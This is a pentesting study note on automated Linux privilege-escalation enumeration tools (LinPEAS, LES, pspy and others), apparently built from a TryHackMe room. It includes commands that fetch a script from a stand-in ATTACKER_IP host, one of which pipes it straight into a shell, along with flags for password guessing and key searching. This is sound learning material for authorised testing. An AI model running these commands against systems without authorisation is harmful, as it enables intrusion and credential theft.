---
title: "Automated Enumeration Tools"
created: 2026-11-16
updated: 2026-12-24
type: tool
tags: [enumeration, linux, privesc, tool]
---

Automated tools speed up Phase 2 enumeration but don't replace understanding. They surface findings — you interpret them, spot false positives, and fill gaps manually. No single tool catches everything, so know several.

---

## Tool Comparison

| Tool | Language | What It Does | Best For |
|------|----------|-------------|----------|
| **LinPEAS** | POSIX `sh` | Comprehensive enumeration with color-coded output — misconfigs, weak permissions, credentials, CVEs | First tool to run; broadest coverage |
| **LinEnum** | Bash | Dumps system info, users, cron, SUID binaries in a readable report | Lightweight alternative when LinPEAS is too noisy |
| **LES** (Linux Exploit Suggester) | Bash | Matches kernel version against known CVEs, suggests applicable exploits | Finding kernel/software exploits after identifying versions |
| **Linux Smart Enumeration** | Mostly POSIX `sh` | Adjustable verbosity levels (0-2) — starts quiet, reveals more detail as level increases | Quick triage at level 0, deep dive at level 2 |
| **Linux Priv Checker** | Python | Enumerates system info and flags common privesc opportunities inline | When Python is available and you want inline annotations |
| **pspy** | Go (binary) | Event-driven process monitoring via inotify — catches short-lived root processes | Finding hidden cron jobs and background scripts that static tools miss |

---

## Getting Tools on Target

Download releases only from the project's own page, and read what you run. The target environment dictates what you can use. No Python? Skip Python-based tools. No wget? Try curl or base64 transfer.

**HTTP server method (most common):**

```bash
# Attacker: serve the tool
python3 -m http.server 8000

# Target: download
wget http://ATTACKER_IP:8000/linpeas.sh
chmod +x linpeas.sh

# Or run it from memory, without writing a file
curl http://ATTACKER_IP:8000/linpeas.sh | sh
```

**SCP (if you have SSH creds):**

```bash
scp linpeas.sh user@TARGET:/tmp/
```

**Base64 (when no transfer tools available):**

```bash
# Attacker: encode
base64 -w0 linpeas.sh > linpeas.b64

# Target: paste and decode
cat << 'EOF' | base64 -d > linpeas.sh
<base64_content>
EOF
```

This suits small scripts. LinPEAS is large, so compress it first (`gzip -c linpeas.sh | base64 -w0`, then `base64 -d | gunzip` on the target). Compare `sha256sum` on both sides afterwards.

---

## LinPEAS

The most comprehensive tool. Color codes findings by severity:

| Color | Meaning |
|-------|---------|
| **Red on yellow** | Configuration that leads to privilege escalation (the project calls it 99% sure) |
| **Red** | Suspicious configuration that could lead to it. Verify by hand |
| **Green** | Known good, judged by name and not by content |
| **Blue** | Users without a shell, mounted devices |
| **Light cyan** | Users with a shell |
| **Light magenta** | Your current user name |

```bash
./linpeas.sh | tee /tmp/linpeas_output.txt
less -R /tmp/linpeas_output.txt          # -R keeps the colors
```

| Flag | Effect |
|------|--------|
| `-s` | Fast and stealthy: skips slow checks and writes nothing to disk |
| `-a` | All checks, including a one-minute process watch and `su` password guessing. Very noisy, don't use it on a client system without agreement |
| `-r` | Regex search for API keys. Can take hours |
| `-o` | Only the check categories you name |

Pipe to `tee` so you can review output later. Also checks for known CVEs in installed software — not just misconfigurations.

---

## Linux Exploit Suggester (LES)

Focuses specifically on software vulnerabilities rather than misconfigurations:

```bash
./linux-exploit-suggester.sh
./linux-exploit-suggester.sh --checksec     # kernel hardening settings
```

Output lists CVEs with:
- **Exposure** — how likely the exploit works on this specific system: `highly probable`, `probable`, or `less probable`
- **Tags** — which distro/kernel versions are confirmed vulnerable
- **Download URL** — link to the public exploit code

**Its list isn't complete.** The project's own backlog showed Copy Fail and Dirty Frag as not yet added when checked in late 2026. A clean result doesn't cover recent kernel bugs, so check those by hand, see [[Page Cache]].

Always read the exploit code before running it. Check requirements (needs gcc? specific kernel config?), understand what it does, and verify it matches your target.

---

## Workflow

1. **Run LinPEAS first** — broadest coverage, highlights the obvious vectors
2. **Run LES** — catches kernel/software CVEs that LinPEAS might flag differently
3. **Run pspy** — reveals hidden scheduled tasks and background processes
4. **Manual verification** — confirm findings, check permissions, test exploitability

Don't rely on a single tool. Each has blind spots — LinPEAS might miss a custom cron wrapper, LES won't find misconfigurations, and pspy only sees what runs during your observation window.

---

## Related Notes

- [[Basic Enumeration]] — manual enumeration commands
- [[Process Snooping]] — pspy and process monitoring in depth
- [[Methodology]] — where automated tools fit in the privesc workflow

## References

- [LinPEAS README](https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/linPEAS/README.md)
- [Linux Exploit Suggester](https://github.com/The-Z-Labs/linux-exploit-suggester)
- [Linux Smart Enumeration](https://github.com/diego-treitos/linux-smart-enumeration)
- Based on: TryHackMe, [*Linux Privilege Escalation*](https://tryhackme.com/room/linprivesc)
